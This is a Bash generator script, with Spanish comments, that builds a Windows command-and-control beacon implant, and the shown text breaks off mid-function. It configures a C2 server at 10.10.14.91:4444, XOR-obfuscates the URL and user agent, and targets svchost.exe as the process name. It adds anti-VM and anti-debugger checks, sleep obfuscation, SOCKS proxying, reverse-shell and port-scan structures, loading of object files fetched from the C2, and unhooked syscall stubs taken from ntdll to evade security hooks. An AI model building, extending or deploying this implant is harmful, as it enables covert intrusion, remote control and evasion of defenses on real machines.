#!/bin/bash

# === beacon-GEN v1.2 ===

set -euo pipefail

# === CONFIGURATION ===
TARGET=""
URL="https://10.10.14.91:4444"
MALEABLE="/pleasesubscribe/v1/users/"
CLIENT_ID="windows"
C2_HOST="10.10.14.91"
C2_USER=""
C2_PASS=""
C2_PORT=4444
AES_KEY=""
USER_AGENT="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
USER_AGENT1="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
USER_AGENT2="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
USER_AGENT3="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
OUTPUT="beacon.exe"
PROCESS_NAME="C:/Windows/System32/svchost.exe"
XOR_KEY_HEX="0x33"
XOR_KEY_DEC="51"
TIMEOUT=15
MAX_SIZE=2097152
BEACON="beacon.enc"
BACKUP="${OUTPUT}.bak"
# === SLEEP OBFUSCATION + SOCKS + PROFILE (new) ===
SLEEP_BASE=6000
MIN_JITTER=30
MAX_JITTER=60
SLEEP_OBFUSCATION=""
SLEEP_ENCRYPT_HEAP="1"
SLEEP_INDIRECT_SYSCALLS="1"
SOCKS_ENABLED="0"
SOCKS_BIND_ADDR="127.0.0.1"
SOCKS_BIND_PORT="1080"
TLS_JA3_HASH=""
DNS_DOMAIN=""
# === LEER ARGUMENTOS ===
# Uso: script.sh [TARGET] [URL] [MALEABLE] [CLIENT_ID] ... [OUTPUT]
# Puedes pasar hasta 14 argumentos (todos los que tienes)

# === FUNCIONES ===
show_help() {
    echo "Uso: $0 [opciones]"
    echo ""
    echo "Opciones:"
    echo "  --target IP               Target IP address (optional)"
    echo "  --url URL                 URL base del C2 (por defecto: $URL)"
    echo "  --maleable PATH           Ruta maleable (por defecto: $MALEABLE)"
    echo "  --client-id ID            ID del cliente (por defecto: $CLIENT_ID)"
    echo "  --c2-host IP              Host del C2 (por defecto: $C2_HOST)"
    echo "  --c2-user USER            Usuario del C2 (por defecto: $C2_USER)"
    echo "  --c2-pass PASS            C2 password (default: $C2_PASS)"
    echo "  --c2-port PORT            Puerto del C2 (por defecto: $C2_PORT)"
    echo "  --aes-key HEX             Clave AES (por defecto: $AES_KEY)"
    echo "  --user-agent UA           User-Agent principal"
    echo "  --user-agent1 UA          User-Agent 1"
    echo "  --user-agent2 UA          User-Agent 2"
    echo "  --user-agent3 UA          User-Agent 3"
    echo "  --key                     0x33 Clave XOR en hexadecimal (por defecto: $XOR_KEY_HEX)"
    echo "  --output FILE             Nombre del archivo de salida (por defecto: $OUTPUT)"
    echo "  -h, --help                Muestra esta ayuda"
    echo "  Ejemplo:                  ./gen_beacon.sh --target 192.168.1.50 --url https://c2.ejemplo.com:8443 --maleable /api/v2/submit --client-id win10-pro --c2-host 192.168.1.10 --c2-user AdminC2 --c2-pass "CHANGE_ME_C2_PASS" --c2-port 8443 --aes-key aabbccddeeff00112233445566778899aabbccddeeff00112233445566778899 --user-agent \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\" --user-agent1 \"Chrome/120.0.0.0 Safari/537.36\" --user-agent2 \"CustomAgent/1.0 (compatible)\" --user-agent3 "BotNet-X/2.5" --key 0x33 --output beacon_personalizado.exe"
    exit 0
}

# === PROCESAR ARGUMENTOS ===
while [[ $# -gt 0 ]]; do
    case $1 in
        --target)
            TARGET="$2"
            shift 2
            ;;
        --url)
            URL="$2"
            shift 2
            ;;
        --maleable)
            MALEABLE="$2"
            shift 2
            ;;
        --client-id)
            CLIENT_ID="$2"
            shift 2
            ;;
        --c2-host)
            C2_HOST="$2"
            shift 2
            ;;
        --c2-user)
            C2_USER="$2"
            shift 2
            ;;
        --c2-pass)
            C2_PASS="$2"
            shift 2
            ;;
        --c2-port)
            C2_PORT="$2"
            shift 2
            ;;
        --aes-key)
            AES_KEY="$2"
            shift 2
            ;;
        --user-agent)
            USER_AGENT="$2"
            shift 2
            ;;
        --user-agent1)
            USER_AGENT1="$2"
            shift 2
            ;;
        --user-agent2)
            USER_AGENT2="$2"
            shift 2
            ;;
        --user-agent3)
            USER_AGENT3="$2"
            shift 2
            ;;
        --key)
            XOR_KEY_HEX="$2"
            XOR_KEY_DEC=$(printf "%d" $XOR_KEY_HEX 2>/dev/null || echo "51")
            if ! [[ "$XOR_KEY_DEC" =~ ^[0-9]+$ ]]; then
                echo "[-] Invalid XOR key after conversion"
                exit 1
            fi
            shift 2
            ;;            
        --output)
            OUTPUT="$2"
            shift 2
            ;;
        --sleep-base)
            SLEEP_BASE="$2"
            shift 2
            ;;
        --min-jitter)
            MIN_JITTER="$2"
            shift 2
            ;;
        --max-jitter)
            MAX_JITTER="$2"
            shift 2
            ;;
        --sleep-obfuscation)
            SLEEP_OBFUSCATION="$2"
            shift 2
            ;;
        --sleep-encrypt-heap)
            SLEEP_ENCRYPT_HEAP="$2"
            shift 2
            ;;
        --sleep-indirect)
            SLEEP_INDIRECT_SYSCALLS="$2"
            shift 2
            ;;
        --socks-enabled)
            SOCKS_ENABLED="$2"
            shift 2
            ;;
        --socks-addr)
            SOCKS_BIND_ADDR="$2"
            shift 2
            ;;
        --socks-port)
            SOCKS_BIND_PORT="$2"
            shift 2
            ;;
        --tls-ja3)
            TLS_JA3_HASH="$2"
            shift 2
            ;;
        --dns-domain)
            DNS_DOMAIN="$2"
            shift 2
            ;;
        -h|--help)
            show_help
            ;;
        *)
            echo "Error: unknown option: $1"
            echo "Usa --help para ver las opciones."
            exit 1
            ;;
    esac
done

# === ANTI-ANALYSIS DEFAULTS FROM PAYLOAD (configurable) ===
# Reads payload.json anti_analysis and exports AA_* build-time defaults;
# explicit environment variables from the caller win over the payload.
if [ -f "${PAYLOAD_FILE:-../../../payload.json}" ]; then
    eval "$(python3 - "${PAYLOAD_FILE:-../../../payload.json}" <<'PYAA'
import json, os, shlex, sys
try:
    aa = json.load(open(sys.argv[1])).get("anti_analysis", {})
except Exception:
    aa = {}

def setting(name, default):
    raw = os.environ.get(name)
    if raw is not None:
        return str(raw)
    return str(default)

print("export AA_SKIP_DEBUGGER=" + shlex.quote(setting("AA_SKIP_DEBUGGER", int(bool(aa.get("skip_debugger", 0))))))
print("export AA_SKIP_BIOS=" + shlex.quote(setting("AA_SKIP_BIOS", int(bool(aa.get("skip_bios", 0))))))
print("export AA_SKIP_UPTIME=" + shlex.quote(setting("AA_SKIP_UPTIME", int(bool(aa.get("skip_uptime", 0))))))
print("export AA_SKIP_RAM=" + shlex.quote(setting("AA_SKIP_RAM", int(bool(aa.get("skip_ram", 0))))))
print("export AA_JITTER_SLEEP=" + shlex.quote(setting("AA_JITTER_SLEEP", int(aa.get("pre_stage_jitter_sec", 0)))))
raw_tokens = str(aa.get("bios_blacklist", "VMWARE,VBOX,XEN,QEMU,INNOTEK"))
tokens = [t.strip() for t in raw_tokens.split(",") if t.strip()]
print("export AA_BIOS_TOKENS_C=" + shlex.quote(",".join('"%s"' % t for t in tokens)))
def truthy(value):
    return str(value).strip().lower() in ("1", "true", "yes", "on")
flags = ""
if truthy(aa.get("allow_vm_build", 0)):
    flags += " -DLZ_ALLOW_VM"
if truthy(aa.get("lab_insecure_tls", 0)):
    flags += " -DLZ_LAB_INSECURE_TLS"
print("export AA_LAB_CFLAGS=" + shlex.quote(flags))
PYAA
)" || true
fi

if [[ -z "$C2_USER" || -z "$C2_PASS" ]]; then
    echo "[-] C2 credentials are required: pass --c2-user and --c2-pass" >&2
    exit 1
fi

# === XOR STRING TO BYTES ===
xor_string() {
    local str="$1"
    local key=$2
    local bytes=()
    for (( i=0; i<${#str}; i++ )); do
        local char="${str:$i:1}"
        local val=$(printf '%d' "'$char")
        bytes+=($(( val ^ key )))
    done
    local IFS=", "
    echo "${bytes[*]}"
}

# Generar arrays ofuscados
OBF_URL_BYTES=$(xor_string "$URL" $XOR_KEY_DEC)
OBF_PROC_BYTES=$(xor_string "$PROCESS_NAME" $XOR_KEY_DEC)
OBF_UA_BYTES=$(xor_string "$USER_AGENT" $XOR_KEY_DEC)

# === SHOW FINAL CONFIGURATION ===
echo "=== CURRENT CONFIGURATION ==="
echo "TARGET: $TARGET"
echo "URL: $URL"
echo "MALEABLE: $MALEABLE"
echo "CLIENT_ID: $CLIENT_ID"
echo "C2_HOST: $C2_HOST"
echo "C2_USER: $C2_USER"
echo "C2_PASS: [redacted]"
echo "C2_PORT: $C2_PORT"
echo "AES_KEY: $AES_KEY"
echo "USER_AGENT: $USER_AGENT"
echo "USER_AGENT1: $USER_AGENT1"
echo "USER_AGENT2: $USER_AGENT2"
echo "USER_AGENT3: $USER_AGENT3"
echo "KEY: $XOR_KEY_HEX"
echo "OUTPUT: $OUTPUT"
echo "SLEEP_BASE: ${SLEEP_BASE}ms"
echo "MIN_JITTER: ${MIN_JITTER}%"
echo "MAX_JITTER: ${MAX_JITTER}%"
echo "SLEEP_OBFUSCATION: ${SLEEP_OBFUSCATION}"
echo "SOCKS: enabled=${SOCKS_ENABLED} addr=${SOCKS_BIND_ADDR} port=${SOCKS_BIND_PORT}"
echo "TLS_JA3: ${TLS_JA3_HASH}"
echo "DNS_DOMAIN: ${DNS_DOMAIN}"

chmod +x build.sh && ./build.sh

# === GENERAR Makefile ===
cat > Makefile << EOF
.PHONY: windows clean upx
windows: beacon.c
	x86_64-w64-mingw32-gcc beacon.c aes.c cJSON.c lb2/lb2.c lb2/curve25519-donna.c lb2/randombytes_impl.c lb2/common/fips202.c lb2/common/sha2.c lb2/mlkem/cbd.c lb2/mlkem/indcpa.c lb2/mlkem/kem.c lb2/mlkem/ntt.c lb2/mlkem/poly.c lb2/mlkem/polyvec.c lb2/mlkem/reduce.c lb2/mlkem/symmetric-shake.c lb2/mlkem/verify.c COFFLoader.o -o $OUTPUT -lwinhttp -lcrypt32 -lws2_32 -liphlpapi -lbcrypt -lshlwapi -lrpcrt4 -lole32 -loleaut32 -luser32 -lntdll -lpsapi -lnetapi32 -lmpr -lsecur32 -DUNICODE -D_UNICODE -D_CRT_SECURE_NO_WARNINGS -I lb2 -I lb2/mlkem -I lb2/common -I . ${AA_LAB_CFLAGS:-}
clean:
	#rm -f $OUTPUT beacon.c
upx:
	upx --best --ultra-brute $OUTPUT
EOF

cat > beacon.c << EOF
#define PSAPI_VERSION 2
#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <winnt.h>
#include <winhttp.h>
#include <wincrypt.h>
#include <bcrypt.h>
#include <ntstatus.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <ctype.h>
#include <io.h>
#include <process.h>
#include <time.h>
#include <iphlpapi.h>
#include <icmpapi.h>
#include <bcrypt.h>
#include <shlobj.h>
#include <objbase.h>
#include <shellapi.h>
#include <winioctl.h>
#include <setjmp.h>
#include <psapi.h>

#include "aes.h"
#include "cJSON.h"
#include "beacon.h"
#include "COFFLoader.h"
#include "lb2.h"

// =================================================================================================
// BOF OUTPUT CAPTURE (desktop BOF plumbing)
// While a BOF runs, its BeaconPrintf/BeaconOutput calls stream into a
// heap buffer the bof: command handler copies into the tasking response,
// so BOF results reach the operator over the encrypted channel.
// =================================================================================================
#define BOF_CAPTURE_MAX (1024 * 1024)
static char *g_bof_capture = NULL;
static DWORD g_bof_capture_len = 0;
static DWORD g_bof_capture_cap = 0;
static volatile LONG g_bof_capture_active = 0;

static void bof_capture_reset(void)
{
    if (!g_bof_capture)
    {
        g_bof_capture = (char *)malloc(BOF_CAPTURE_MAX);
        if (!g_bof_capture)
        {
            g_bof_capture_active = 0;
            return;
        }
        g_bof_capture_cap = BOF_CAPTURE_MAX;
    }
    g_bof_capture_len = 0;
    g_bof_capture[0] = '\0';
    InterlockedExchange(&g_bof_capture_active, 1);
}

static void bof_capture_end(void)
{
    InterlockedExchange(&g_bof_capture_active, 0);
    if (g_bof_capture)
        g_bof_capture[g_bof_capture_len] = '\0';
}

static BOOL bof_capture_debug_line(const char *data, DWORD remaining)
{
    if (remaining >= 7 && strncmp(data, "[DEBUG]", 7) == 0)
        return TRUE;
    if (remaining >= 5 && strncmp(data, "[BOF]", 5) == 0)
        return TRUE;
    return FALSE;
}

static void bof_capture_append(const char *data, DWORD len)
{
    if (!g_bof_capture_active || !g_bof_capture || !data)
        return;
    BOOL line_start = (g_bof_capture_len == 0) || (g_bof_capture[g_bof_capture_len - 1] == '\n');
    for (DWORD i = 0; i < len && g_bof_capture_len < g_bof_capture_cap - 1;)
    {
        if (line_start && bof_capture_debug_line(data + i, len - i))
        {
            while (i < len && data[i] != '\n')
                i++;
            if (i < len)
                i++;
            continue;
        }
        line_start = FALSE;
        g_bof_capture[g_bof_capture_len++] = data[i];
        if (data[i] == '\n')
            line_start = TRUE;
        i++;
    }
    g_bof_capture[g_bof_capture_len] = '\0';
}

// The C2 /bof/ endpoint serves base64(obj) + CRLF (the upstream wire
// format shared with the Linux beacon); decode before handing the raw
// COFF object to RunCOFF.
static unsigned char *bof_base64_decode(const unsigned char *src, DWORD src_len, DWORD *out_len)
{
    static signed char table[256];
    static int table_ready = 0;
    unsigned char *dst = NULL;
    unsigned int acc = 0;
    int bits = 0;
    DWORD written = 0;

    if (!table_ready)
    {
        for (int i = 0; i < 256; i++)
            table[i] = -1;
        for (int i = 'A'; i <= 'Z'; i++)
            table[i] = (signed char)(i - 'A');
        for (int i = 'a'; i <= 'z'; i++)
            table[i] = (signed char)(i - 'a' + 26);
        for (int i = '0'; i <= '9'; i++)
            table[i] = (signed char)(i - '0' + 52);
        table['+'] = 62;
        table['/'] = 63;
        table_ready = 1;
    }
    dst = (unsigned char *)malloc(src_len / 4 * 3 + 4);
    if (!dst)
        return NULL;
    for (DWORD i = 0; i < src_len; i++)
    {
        signed char value = table[src[i]];
        if (value < 0)
            continue;
        acc = (acc << 6) | (unsigned int)value;
        bits += 6;
        if (bits >= 8)
        {
            bits -= 8;
            dst[written++] = (unsigned char)((acc >> bits) & 0xFF);
        }
    }
    *out_len = written;
    return dst;
}
// =================================================================================================
// NTAPI TYPE DEFINITIONS (required for NtCreateFile)
// =================================================================================================
#ifndef _NTDEF_
typedef LONG NTSTATUS;
typedef NTSTATUS *PNTSTATUS;
#endif

#ifndef _NTSTATUS_DEFINED
#define _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#endif

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

typedef NTSTATUS(NTAPI* myNtResumeThread)(
    HANDLE ThreadHandle,
    PULONG PreviousSuspendCount
);

typedef struct _UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR Buffer;
} UNICODE_STRING, *PUNICODE_STRING;

typedef struct _OBJECT_ATTRIBUTES {
    ULONG Length;
    HANDLE RootDirectory;
    PUNICODE_STRING ObjectName;
    ULONG Attributes;
    PVOID SecurityDescriptor;
    PVOID SecurityQualityOfService;
} OBJECT_ATTRIBUTES, *POBJECT_ATTRIBUTES;

typedef struct _IO_STATUS_BLOCK {
    union {
        NTSTATUS Status;
        PVOID Pointer;
    };
    ULONG_PTR Information;
} IO_STATUS_BLOCK, *PIO_STATUS_BLOCK;

#define OBJ_CASE_INSENSITIVE 0x00000040L
#ifndef FILE_SYNCHRONOUS_IO_NONALERT
#define FILE_SYNCHRONOUS_IO_NONALERT 0x20
#endif
#define FILE_NON_DIRECTORY_FILE 0x00000040
#define FILE_DIRECTORY_FILE 0x00000001


// Declaraciones manuales de funciones NTAPI
NTSYSAPI VOID NTAPI RtlInitUnicodeString(
    PUNICODE_STRING DestinationString,
    PCWSTR SourceString
);

NTSYSAPI ULONG NTAPI RtlNtStatusToDosError(NTSTATUS Status);

// Convierte UTF-8 a wide string
WCHAR* UTF8ToWide(const char* utf8) {
    int len = MultiByteToWideChar(CP_UTF8, 0, utf8, -1, NULL, 0);
    WCHAR* wide = (WCHAR*)malloc(len * sizeof(WCHAR));
    if (wide) {
        MultiByteToWideChar(CP_UTF8, 0, utf8, -1, wide, len);
    }
    return wide;
}


#pragma warning(disable: 4005)
#pragma comment(lib, "secur32.lib")
#pragma comment(lib, "rpcrt4.lib")
#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "icmpapi.lib")
#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "user32.lib")
// =================================================================================================
// CONFIGURATION
// =================================================================================================

// === STRING OBFUSCATION ===
unsigned char OBF_TARGET_PROCESS[] = { $OBF_PROC_BYTES, 0 };
unsigned char OBF_USER_AGENT[] = { $OBF_UA_BYTES, 0 };

// === CONFIGURATION ===
#define XOR_KEY $XOR_KEY_HEX
#define DEBUG
#define TIMEOUT $TIMEOUT
#define MAX_RESPONSE_SIZE $MAX_SIZE
#define MAX_DOWNLOAD_SIZE (64U * 1024U * 1024U)
#define C2_URL "$URL"
#define MALEABLE "$MALEABLE"
#define CLIENT_ID "$CLIENT_ID"
#define LCLIENT_ID L"$CLIENT_ID"
#define SLEEP_BASE $SLEEP_BASE  // ms
#define MIN_JITTER $MIN_JITTER    // $MIN_JITTER%
#define MAX_JITTER $MAX_JITTER    // $MAX_JITTER%
#define MAX_RETRIES 3
#define C2_HOST "$C2_HOST"
#define LC2_HOST L"$C2_HOST"
#define C2_USER "$C2_USER"
#define C2_PASS "$C2_PASS"
#define C2_PORT $C2_PORT
#define CONFIG_PATH L"/config.json"
#define C2_PATH "$MALEABLE$CLIENT_ID"
#define LC2_PATH L"$MALEABLE$CLIENT_ID"
static char g_client_id[64] = CLIENT_ID;
static char g_c2_path[128] = "$MALEABLE" CLIENT_ID;
static WCHAR g_lc2_path[128] = L"$MALEABLE" LCLIENT_ID;

static BOOL valid_runtime_client_id(const char* value) {
    size_t length = value ? strlen(value) : 0;
    if (length == 0 || length >= sizeof(g_client_id)) return FALSE;
    if (!isalnum((unsigned char)value[0])) return FALSE;
    for (size_t index = 0; index < length; index++) {
        char ch = value[index];
        if (!isalnum((unsigned char)ch) && ch != '_' && ch != '-') return FALSE;
    }
    return TRUE;
}

static void init_client_id(void) {
    char candidate[64] = {0};
    DWORD env_len = GetEnvironmentVariableA("LZ_CLIENT_ID", candidate, sizeof(candidate));
    if (env_len == 0 || env_len >= sizeof(candidate)) {
        candidate[0] = '\0';
        char path[MAX_PATH] = {0};
        if (GetModuleFileNameA(NULL, path, sizeof(path))) {
            char* base = strrchr(path, '\\\\');
            base = base ? base + 1 : path;
            char* dot = strrchr(base, '.');
            if (dot) *dot = '\0';
            const char* suffix = strstr(base, "beacon_");
            if (suffix) {
                strncpy(candidate, suffix, sizeof(candidate) - 1);
                candidate[sizeof(candidate) - 1] = '\0';
            }
        }
    }
    if (valid_runtime_client_id(candidate)) {
        strncpy(g_client_id, candidate, sizeof(g_client_id) - 1);
        g_client_id[sizeof(g_client_id) - 1] = '\0';
    }
    snprintf(g_c2_path, sizeof(g_c2_path), "%s%s", MALEABLE, g_client_id);
    MultiByteToWideChar(CP_ACP, 0, g_c2_path, -1, g_lc2_path, (int)(sizeof(g_lc2_path) / sizeof(WCHAR)));
}
#ifndef min
#define min(a,b) (((a) < (b)) ? (a) : (b))
#endif
#ifndef SECURITY_FLAG_IGNORE_REVOCATION
#define SECURITY_FLAG_IGNORE_REVOCATION 0x00000080
#endif
#ifndef INVALID_SOCKET
#define INVALID_SOCKET (SOCKET)(~0)
#endif
#define USER_AGENT  L"$USER_AGENT"
#define USER_AGENT_A "$USER_AGENT"
#define IMAGE_DOS_SIGNATURE 0x5A4D
#define IMAGE_NT_SIGNATURE 0x00004550
#define IMAGE_NT_OPTIONAL_HDR32_MAGIC 0x10b
#define IMAGE_NT_OPTIONAL_HDR64_MAGIC 0x20b
#ifndef SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE
#define SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE 0x00000010
#endif
#ifndef SECURITY_FLAG_IGNORE_INVALID_POLICY
#define SECURITY_FLAG_IGNORE_INVALID_POLICY   0x00000020
#endif
#ifndef _SECURITY_PACKAGE_DEFINITION_
#define _SECURITY_PACKAGE_DEFINITION_
#endif 
#ifndef _PROCESS_BASIC_INFORMATION_
#define _PROCESS_BASIC_INFORMATION_
#ifndef _SP_LSA_MODE_INITIALIZE_DEFINED_
#define _SP_LSA_MODE_INITIALIZE_DEFINED_

#endif

// Also define the ProcessInformationClass constant if not present
#ifndef ProcessBasicInformation
#define ProcessBasicInformation 0
#endif

#define CHECK_ERROR(cond, msg) \
    do { \
        if (!(cond)) { \
            printf("[-] %s: %lu\n", msg, GetLastError()); \
            return FALSE; \
        } \
    } while(0)


typedef struct _PROCESS_BASIC_INFORMATION {
    LONG ExitStatus;
    PVOID PebBaseAddress;
    ULONG_PTR AffinityMask;
    LONG BasePriority;
    ULONG_PTR UniqueProcessId;
    ULONG_PTR InheritedFromUniqueProcessId;
} PROCESS_BASIC_INFORMATION, *PPROCESS_BASIC_INFORMATION;


typedef struct {
    SOCKET client;
    SOCKET server;
    BOOL active;
    char listenIP[16];
    int listenPort;
} ProxySession;

typedef struct {
    SOCKET client;
    char listenIP[16];
    int listenPort;
    char targetIP[16];
    int targetPort;
    ProxySession* session;
} ProxyThreadData;

typedef struct {
    char host[32];
    int port;
} ReverseArgs;

typedef struct {
    char targetIP[32];
    int ports[64];
    int numPorts;
} PortScannerArgs;


typedef struct {
    int reverse_shell_port;
    char rhost[256];
    char debug_implant[32];
    int ports[64];
    int num_ports;
} LazyDataType;

typedef struct {
    SOCKET listenSocket;
    BOOL running;
    char listenIP[16];
    int listenPort;
    char targetIP[16];
    int targetPort;
} ProxyListener;

typedef struct {
    SOCKET listenSocket;
    BOOL running;
    int listenPort;
} SocksListener;

typedef struct {
    SOCKET client;
} SocksConn;


LazyDataType lazyconf;

// Definitions
static CRITICAL_SECTION proxyMutex;
static ProxySession proxySessions[100];
static int numProxySessions = 0;

static ProxyListener proxyListeners[10];
static int numProxyListeners = 0;
static BOOL proxyInitialized = FALSE;

static SocksListener socksListeners[10];
static int numSocksListeners = 0;

// === FIRMA DE SpLsaModeInitialize (MinGW compatible) ===

typedef NTSTATUS (NTAPI *SpLsaModeInitialize_t)(
    ULONG LsaVersion,
    PULONG PackageVersion,
    void** ppTables,      
    PULONG pcTables
);

#endif // _SECURITY_PACKAGE_DEFINITION_

// === DEFINITION OF SpLsaModeInitialize (standard signature) ===
#ifndef SECURITY_KERNEL
typedef NTSTATUS (NTAPI *PSECPKG_KERNEL_FUNCTION)(
    PVOID PackageContext,
    PVOID Argument1,
    PVOID Argument2
);
#endif


// Clave AES-256 en bytes

BYTE aes_key[32];

// =================================================================================================
// UNHOOKED SYSCALL STUBS
// =================================================================================================
#define SYSCALL_STUB_SIZE 23

typedef NTSTATUS(NTAPI* myNtCreateFile)(
    PHANDLE FileHandle,
    ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes,
    PIO_STATUS_BLOCK IoStatusBlock,
    PLARGE_INTEGER AllocationSize,
    ULONG FileAttributes,
    ULONG ShareAccess,
    ULONG CreateDisposition,
    ULONG CreateOptions,
    PVOID EaBuffer,
    ULONG EaLength
);

typedef NTSTATUS(NTAPI* myNtWriteVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID BaseAddress,
    PVOID Buffer,
    SIZE_T BufferSize,
    PSIZE_T NumberOfBytesWritten
);

typedef NTSTATUS(NTAPI* myNtProtectVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID* BaseAddress,
    PSIZE_T RegionSize,
    ULONG NewProtect,
    PULONG OldProtect
);

typedef NTSTATUS(NTAPI* myNtCreateThreadEx)(
    PHANDLE ThreadHandle,
    ACCESS_MASK DesiredAccess,
    LPVOID ObjectAttributes,
    HANDLE ProcessHandle,
    LPTHREAD_START_ROUTINE StartRoutine,
    LPVOID Argument,
    ULONG CreateFlags,
    SIZE_T ZeroBits,
    SIZE_T StackSize,
    SIZE_T MaximumStackSize,
    LPVOID AttributeList
);

// Stubs globales
myNtCreateFile g_pNtCreateFileUnhooked = NULL;
myNtWriteVirtualMemory g_pNtWriteVirtualMemoryUnhooked = NULL;
myNtProtectVirtualMemory g_pNtProtectVirtualMemoryUnhooked = NULL;
myNtResumeThread g_pNtResumeThreadUnhooked = NULL;
myNtCreateThreadEx g_pNtCreateThreadExUnhooked = NULL;

// Convierte RVA a offset en archivo
PVOID RVAtoRawOffset(DWORD_PTR RVA, PIMAGE_SECTION_HEADER section)
{
    return (PVOID)(RVA - section->VirtualAddress + section->PointerToRawData);
}

// Encuentra y copia el stub de la syscall
BOOL GetSyscallStub(
    LPCSTR functionName,
    PIMAGE_EXPORT_DIRECTORY exportDirectory,
    LPVOID fileData,
    PIMAGE_SECTION_HEADER textSection,
    PIMAGE_SECTION_HEADER rdataSection,
    LPVOID syscallStub
) {
    PDWORD addressOfNames = (PDWORD)RVAtoRawOffset(
        (DWORD_PTR)fileData + exportDirectory->AddressOfNames, rdataSection);

    PDWORD addressOfFunctions = (PDWORD)RVAtoRawOffset(
        (DWORD_PTR)fileData + exportDirectory->AddressOfFunctions, rdataSection);

    PWORD  addressOfNameOrdinals = (PWORD)RVAtoRawOffset(
        (DWORD_PTR)fileData + exportDirectory->AddressOfNameOrdinals, rdataSection);

    for (DWORD i = 0; i < exportDirectory->NumberOfNames; i++)
    {
        DWORD_PTR nameRVA = addressOfNames[i];
        char* name = (char*)RVAtoRawOffset((DWORD_PTR)fileData + nameRVA, rdataSection);

        if (strcmp(name, functionName) == 0)
        {
            WORD ordinal = addressOfNameOrdinals[i];
            DWORD functionRVA = addressOfFunctions[ordinal];
            BYTE* functionBytes = (BYTE*)RVAtoRawOffset((DWORD_PTR)fileData + functionRVA, textSection);
            memcpy(syscallStub, functionBytes, SYSCALL_STUB_SIZE);
            return TRUE;
        }
    }
    return FALSE;
}

// Inicializa los stubs unhooked desde disco
BOOL InitializeUnhookedSyscalls()
{
    // Reservar memoria para stubs
    char* stubCreateFile = VirtualAlloc(NULL, SYSCALL_STUB_SIZE, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    char* stubWriteMem = VirtualAlloc(NULL, SYSCALL_STUB_SIZE, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!stubCreateFile || !stubWriteMem) {
        if (stubCreateFile) VirtualFree(stubCreateFile, 0, MEM_RELEASE);
        if (stubWriteMem) VirtualFree(stubWriteMem, 0, MEM_RELEASE);
        return FALSE;
    }

    // Abrir y leer ntdll.dll desde disco
    HANDLE hFile = CreateFileA("C:\\\\Windows\\\\System32\\\\ntdll.dll", GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        VirtualFree(stubCreateFile, 0, MEM_RELEASE);
        VirtualFree(stubWriteMem, 0, MEM_RELEASE);
        return FALSE;
    }

    DWORD fileSize = GetFileSize(hFile, NULL);
    LPVOID fileData = VirtualAlloc(NULL, fileSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!fileData) {
        CloseHandle(hFile);
        VirtualFree(stubCreateFile, 0, MEM_RELEASE);
        VirtualFree(stubWriteMem, 0, MEM_RELEASE);
        return FALSE;
    }

    DWORD bytesRead;
    if (!ReadFile(hFile, fileData, fileSize, &bytesRead, NULL)) {
        CloseHandle(hFile);
        VirtualFree(fileData, 0, MEM_RELEASE);
        VirtualFree(stubCreateFile, 0, MEM_RELEASE);
        VirtualFree(stubWriteMem, 0, MEM_RELEASE);
        return FALSE;
    }
    CloseHandle(hFile);

    // Parsear headers
    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)fileData;
    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((BYTE*)fileData + dosHeader->e_lfanew);

    // Encontrar secciones .text y .rdata
    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(ntHeaders);
    PIMAGE_SECTION_HEADER textSection = NULL;
    PIMAGE_SECTION_HEADER rdataSection = NULL;

    for (int i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++, section++)
    {
        if (strcmp((char*)section->Name, ".text") == 0)
            textSection = section;
        else if (strcmp((char*)section->Name, ".rdata") == 0)
            rdataSection = section;
    }

    if (!textSection || !rdataSection) {
        VirtualFree(fileData, 0, MEM_RELEASE);
        VirtualFree(stubCreateFile, 0, MEM_RELEASE);
        VirtualFree(stubWriteMem, 0, MEM_RELEASE);
        return FALSE;
    }

    // Obtener export table
    DWORD exportRVA = ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    PIMAGE_EXPORT_DIRECTORY exportDir = (PIMAGE_EXPORT_DIRECTORY)RVAtoRawOffset(
        (DWORD_PTR)fileData + exportRVA, rdataSection);

    // Extraer stub de NtCreateFile
    if (!GetSyscallStub("NtCreateFile", exportDir, fileData, textSection, rdataSection, stubCreateFile)) {
        VirtualFree(fileData, 0, MEM_RELEASE);
        VirtualFree(stubCreateFile, 0, MEM_RELEASE);
        VirtualFree(stubWriteMem, 0, MEM_RELEASE);
        return FALSE;
    }

    // Extraer stub de NtWriteVirtualMemory
